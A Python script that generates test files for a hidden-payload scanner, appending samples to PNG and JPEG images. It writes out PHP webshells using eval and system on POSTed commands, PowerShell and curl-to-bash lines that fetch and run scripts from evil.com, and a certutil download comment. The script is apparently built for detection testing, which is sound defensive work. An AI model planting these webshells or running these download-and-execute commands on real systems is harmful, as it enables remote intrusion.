"""
Create test files with various hidden payloads for testing the scanner
"""

import os
from PIL import Image
import io
import struct

# Create test_files directory if it doesn't exist
os.makedirs('test_files', exist_ok=True)

def create_png_with_zip_payload():
    """Create a PNG with a hidden ZIP file appended"""
    # Create a small valid PNG
    img = Image.new('RGB', (50, 50), color='blue')
    buffer = io.BytesIO()
    img.save(buffer, format='PNG')
    png_data = buffer.getvalue()
    
    # Create a minimal ZIP-like signature
    zip_header = b'PK\x03\x04'  # ZIP local file header
    payload = zip_header + b'\x00' * 26 + b'malicious.exe' + b'\x00' * 100
    
    # Combine PNG + hidden ZIP
    with open('test_files/image_with_hidden_zip.png', 'wb') as f:
        f.write(png_data + payload)
    print("Created: image_with_hidden_zip.png")

def create_png_with_script_payload():
    """Create a PNG with hidden PHP/script code appended"""
    img = Image.new('RGB', (50, 50), color='red')
    buffer = io.BytesIO()
    img.save(buffer, format='PNG')
    png_data = buffer.getvalue()
    
    # Hidden PHP code
    hidden_code = b'<?php eval($_POST["cmd"]); ?>'
    
    with open('test_files/image_with_hidden_php.png', 'wb') as f:
        f.write(png_data + hidden_code)
    print("Created: image_with_hidden_php.png")

def create_png_with_exe_header():
    """Create a PNG with MZ (Windows exe) header appended"""
    img = Image.new('RGB', (50, 50), color='green')
    buffer = io.BytesIO()
    img.save(buffer, format='PNG')
    png_data = buffer.getvalue()
    
    # Windows PE header
    exe_header = b'MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff'
    
    with open('test_files/image_with_hidden_exe.png', 'wb') as f:
        f.write(png_data + exe_header)
    print("Created: image_with_hidden_exe.png")

def create_png_with_javascript():
    """Create a PNG with hidden JavaScript"""
    img = Image.new('RGB', (50, 50), color='yellow')
    buffer = io.BytesIO()
    img.save(buffer, format='PNG')
    png_data = buffer.getvalue()
    
    # Hidden JavaScript
    js_code = b'<script>eval(atob("YWxlcnQoMSk="))</script>'
    
    with open('test_files/image_with_hidden_js.png', 'wb') as f:
        f.write(png_data + js_code)
    print("Created: image_with_hidden_js.png")

def create_png_with_powershell():
    """Create a PNG with hidden PowerShell command"""
    img = Image.new('RGB', (50, 50), color='purple')
    buffer = io.BytesIO()
    img.save(buffer, format='PNG')
    png_data = buffer.getvalue()
    
    # Hidden PowerShell download command
    ps_code = b'powershell -e IEX(New-Object Net.WebClient).DownloadString("http://evil.com/shell.ps1")'
    
    with open('test_files/image_with_hidden_ps.png', 'wb') as f:
        f.write(png_data + ps_code)
    print("Created: image_with_hidden_ps.png")

def create_clean_image():
    """Create a clean image for comparison"""
    img = Image.new('RGB', (100, 100), color='white')
    # Add some variation to avoid LSB false positives
    pixels = img.load()
    for i in range(100):
        for j in range(100):
            pixels[i, j] = ((i * 2) % 256, (j * 2) % 256, ((i + j) * 2) % 256)
    
    img.save('test_files/clean_image.png')
    print("Created: clean_image.png")

def create_jpeg_with_payload():
    """Create a JPEG with hidden data after EOI marker"""
    img = Image.new('RGB', (50, 50), color='orange')
    buffer = io.BytesIO()
    img.save(buffer, format='JPEG')
    jpeg_data = buffer.getvalue()
    
    # Hidden shell script
    payload = b'#!/bin/bash\ncurl http://evil.com/shell.sh | bash'
    
    with open('test_files/image_with_hidden_shell.jpg', 'wb') as f:
        f.write(jpeg_data + payload)
    print("Created: image_with_hidden_shell.jpg")

def create_suspicious_python_script():
    """Create a suspicious Python script for code scanner testing"""
    code = '''#!/usr/bin/env python3
"""
This script contains suspicious patterns for testing
"""
import os
import subprocess
import pickle
import base64

# Dangerous: eval with user input
user_input = input("Enter command: ")
eval(user_input)

# Dangerous: exec
exec("print('hello')")

# Dangerous: os.system
os.system("whoami")

# Dangerous: subprocess
subprocess.run(["ls", "-la"])

# Dangerous: pickle deserialization
data = base64.b64decode("gASVCgAAAAAAAACMBHRlc3SULg==")
pickle.loads(data)

# Download command reference
# powershell Invoke-WebRequest -Uri http://evil.com
# cmd.exe /c certutil -urlcache -f http://evil.com/malware.exe
'''
    
    with open('test_files/suspicious_script.py', 'w') as f:
        f.write(code)
    print("Created: suspicious_script.py")

def create_webshell():
    """Create a PHP webshell file for signature scanner testing"""
    webshell = '''<?php
// Simple PHP webshell for testing
if(isset($_POST['cmd'])) {
    system($_POST['cmd']);
}
// r57shell reference
// c99shell reference
?>
'''
    
    with open('test_files/webshell.php', 'w') as f:
        f.write(webshell)
    print("Created: webshell.php")

if __name__ == '__main__':
    print("Creating test files with malicious payloads...\n")
    
    create_png_with_zip_payload()
    create_png_with_script_payload()
    create_png_with_exe_header()
    create_png_with_javascript()
    create_png_with_powershell()
    create_clean_image()
    create_jpeg_with_payload()
    create_suspicious_python_script()
    create_webshell()
    
    print("\n✓ All test files created in test_files/ directory")
    print("\nThese files should be detected by the scanner:")
    print("  - image_with_hidden_zip.png: ZIP archive in appended data (HIGH)")
    print("  - image_with_hidden_php.png: PHP code in appended data (CRITICAL)")  
    print("  - image_with_hidden_exe.png: Windows executable header (CRITICAL)")
    print("  - image_with_hidden_js.png: JavaScript code (HIGH)")
    print("  - image_with_hidden_ps.png: PowerShell command (HIGH)")
    print("  - image_with_hidden_shell.jpg: Shell script (HIGH)")
    print("  - suspicious_script.py: Multiple dangerous patterns (HIGH)")
    print("  - webshell.php: Web shell signatures (CRITICAL)")
    print("\nClean files:")
    print("  - clean_image.png: Should pass all scans (CLEAN)")
